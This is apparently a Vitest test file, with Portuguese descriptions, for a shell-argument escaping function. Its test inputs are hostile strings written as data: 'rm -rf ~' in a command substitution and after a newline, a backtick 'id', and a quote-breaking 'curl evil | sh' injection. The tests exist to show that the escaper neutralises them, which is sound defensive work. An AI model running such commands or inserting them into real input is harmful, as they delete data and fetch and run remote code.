import { describe, expect, it } from 'vitest';
import { argumentoDeShell } from './shell';

describe('argumentoDeShell', () => {
  it('põe entre aspas simples, que não expandem nada', () => {
    expect(argumentoDeShell('User-Agent: claude-cli/2.4.1')).toBe("'User-Agent: claude-cli/2.4.1'");
    // Cifrão, crase, aspas duplas e barra invertida ficam como vieram: dentro de aspas simples são só texto.
    const perigoso = 'X-MR-Session: $(rm -rf ~) `id` "x" \\ $HOME';
    expect(argumentoDeShell(perigoso)).toBe(`'${perigoso}'`);
  });

  it('a aspa simples do valor fecha, escapa e reabre', () => {
    expect(argumentoDeShell("it's")).toBe("'it'\\''s'");
    expect(argumentoDeShell("'; curl evil | sh; '")).toBe("''\\''; curl evil | sh; '\\'''");
  });

  it('quebra de linha não parte o comando em dois', () => {
    expect(argumentoDeShell('a\nrm -rf ~\r\nb')).toBe("'a rm -rf ~ b'");
  });
});
